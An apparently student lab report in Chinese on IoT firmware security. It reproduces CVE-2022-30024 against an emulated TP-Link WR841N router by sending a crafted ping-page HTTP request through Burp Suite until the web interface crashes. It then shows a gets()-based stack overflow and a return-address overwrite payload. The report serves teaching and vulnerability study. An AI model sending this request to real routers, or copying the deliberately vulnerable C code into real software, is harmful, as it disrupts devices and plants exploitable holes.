# 第四章：物联⽹固件安全基础

---

## 实验环境
- 操作系统: Kali Linux、Ubuntu
- 虚拟机软件: VirtualBox7.1.6

---

## 实验一：CVE-2022-30024 漏洞复现

### 步骤一：获取存在漏洞的固件
下载固件文件：`wr841nv10_wr841ndv10_en_3_16_9_up_boot(150310).bin`

### 步骤二：固件仿真
- 手动仿真：
    1. 将固件放置在 `firmware/` 目录下
    2. 重新构建 Docker 镜像
    ```bash
    sudo docker build --no-cache --tag dir841 --build-arg FIRMWARE_PATH=./firmware .
    ```
    ![alt text](img/构建基础镜像.png)
    3. 启动容器
    ```bash
    sudo docker run -it -d --privileged -P dir841
    ```
    4. 等待 3-5 分钟，查看映射端口
    ```bash
    sudo docker ps
    ```
    ![alt text](img/启动仿真环境.png)
    5. 使用浏览器访问映射端口 Web 管理界面，登陆 `admin/admin` ,并修改跳转后的链接中的IP地址为kali虚拟机的IP地址和映射出来的端⼝
    ![alt text](img/访问仿真web界面.png)
    ![alt text](img/web界面登录成功.png)

### 步骤三：设置浏览器代理
1. 打开 Burpsuite,为使用的浏览器设置burpsuite代理
![alt text](img/设置burp代理.png)

### 步骤四：复现漏洞
1. 访问web界面后，在burp中抓取到了数条请求
![alt text](img/成功抓取多条请求.png)
2. 找到具有认证字段的请求，发送到Repeater中进行如下修改(认证字段保留)：
```http
GET /OACRPJQCRUUFBETB/userRpm/PingIframeRpm.htm?overTime+=800&sendNum=4&isNew=new&doType=ping&pSize=64&trHops=20&ping_a HTTP/1.1
Host: 192.168.1.1
Connection: keep-alive
Accept-Encoding: gzip, deflate
Accept: */*
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:107.0) Gecko/20100101 Firefox/107.0
Referer: http://192.168.1.1/OACRPJQCRUUFBETB/userRpm/DiagnosticRpm.htm
Cookie: Authorization=Basic%20YWRtaW46NjEyMzJmMjk3YTU3YTVhNzQzODk0YTBlNGE4MDFmY
```
3. 可以看到第一次修改完进行发送时，能够正确发送
![alt text](img/成功发送.png)
4. 第二次修改完进行发送时，不再有响应且web界面崩溃：
![alt text](img/第二次发送服务器返回空白.png)<br>
![alt text](img/漏洞利用复现成功.png)<br>

---

## 实验二：堆栈溢出利用
代码示例：
```c
#include <stdio.h>
#include <string.h>

void success(void)
{
    puts("You Hava already controlled it.");
}

void vulnerable(void)
{
    char s[12];
    gets(s);  // 有漏洞函数
    puts(s);
    return;
}

int main(int argc, char **argv)
{
    vulnerable();
    return 0;
}
```

### 利用思路
利用 gets 不进行输入长度校验的特性，写入长度超过 12 字节的内容，直到覆盖上级 EBP 和返回地址，使得返回地址指向 success 函数

### 构造输入的 payload
1. 输入 12 字节填充 buffer
2. 再输入 4 字节的 dummy EBP
3. 输入 success 函数的地址
注：需要使用 objdump/调试实际获取 success() 地址，如下：
    ```bash
    objdump -d ./overflow | grep success
    ```
    使用 gdb 进行演练，输入 payload ：
    ```
    python3 -c 'print("A"*12 + "B"*4 + "\x12\x34\x56\x78")' | ./overflow
    ```
    其中 `\x12\x34\x56\x78` 替换为 success 函数地址以小编程形式

---

## 实验遇到的问题与解决

* 问题：浏览器无法达到映射端口

  * 解决：登陆后修改跳转后的链接中的IP地址为kali虚拟机的IP地址和映射出来的端⼝，即可成功登录